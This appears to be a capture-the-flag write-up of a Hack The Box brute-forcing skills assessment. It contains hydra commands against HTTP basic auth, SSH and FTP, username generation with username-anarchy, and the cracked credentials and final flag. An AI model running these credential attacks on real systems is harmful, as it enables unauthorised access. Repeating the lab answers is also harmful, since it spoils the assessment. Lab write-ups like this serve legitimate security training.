---
icon: key
noIndex: true
---


# Skills assessment

## Skills Assessment Part 1

The first part of the skills assessment will require you to brute-force the the target instance. Successfully finding the correct login will provide you with the username you will need to start Skills Assessment Part 2.

You might find the following wordlists helpful in this engagement: [usernames.txt](https://github.com/danielmiessler/SecLists/blob/master/Usernames/top-usernames-shortlist.txt) and [passwords.txt](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Common-Credentials/2023-200_most_used_passwords.txt)

<details>

<summary>What is the password for the basic auth login?</summary>

{% code overflow="wrap" %}
```bash
hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt 154.57.164.67 -s 31179 http-get /
```
{% endcode %}

* Admin123

</details>

<details>

<summary>After successfully brute forcing the login, what is the username you have been given for the next part of the skills assessment?</summary>

* satwossh

</details>

## Skills Assessment Part 2

This is the second part of the skills assessment. `YOU NEED TO COMPLETE THE FIRST PART BEFORE STARTING THIS`. Use the username you were given when you completed part 1 of the skills assessment to brute force the login on the target instance.

<details>

<summary>What is the username of the ftp user you find via brute-forcing?</summary>

{% code overflow="wrap" %}
```bash
hydra -l satwossh -P 2023-200_most_used_passwords.txt ssh://154.57.164.66:30473 -t 16 -vV -I
```
{% endcode %}

* password1

{% code overflow="wrap" %}
```bash
ssh satwossh@154.57.164.66 -p 30473
```
{% endcode %}

{% code overflow="wrap" %}
```bash
satwossh@ng-111804-loginbfsatwo-izb92-9847485c7-9c75b:~$ cat IncidentReport.txt
System Logs - Security Report

Date: 2024-09-06

Upon reviewing recent FTP activity, we have identified suspicious behavior linked to a specific user. The user **Thomas Smith** has been regularly uploading files to the server during unusual hours and has bypassed multiple security protocols. This activity requires immediate investigation.

All logs point towards Thomas Smith being the FTP user responsible for recent questionable transfers. We advise closely monitoring this user’s actions and reviewing any files uploaded to the FTP server.

Security Operations Teamsatwossh@ng-111804-loginbfsatwo-izb92-9847485c7-9c75b:~$
```
{% endcode %}

* thomas

</details>

<details>

<summary>What is the flag contained within flag.txt</summary>

{% code overflow="wrap" %}
```bash
./username-anarchy Thomas Smith > thomas_usernames.txt

TERM=xterm hydra -L thomas_usernames.txt -P passwords.txt ftp://127.0.0.1 -vV
```
{% endcode %}

* thomas
* chocolate!

{% code overflow="wrap" %}
```bash
ssh thomas@154.57.164.66 -p 30473
```
{% endcode %}

* HTB{brut3f0rc1ng\_succ3ssful}

</details>
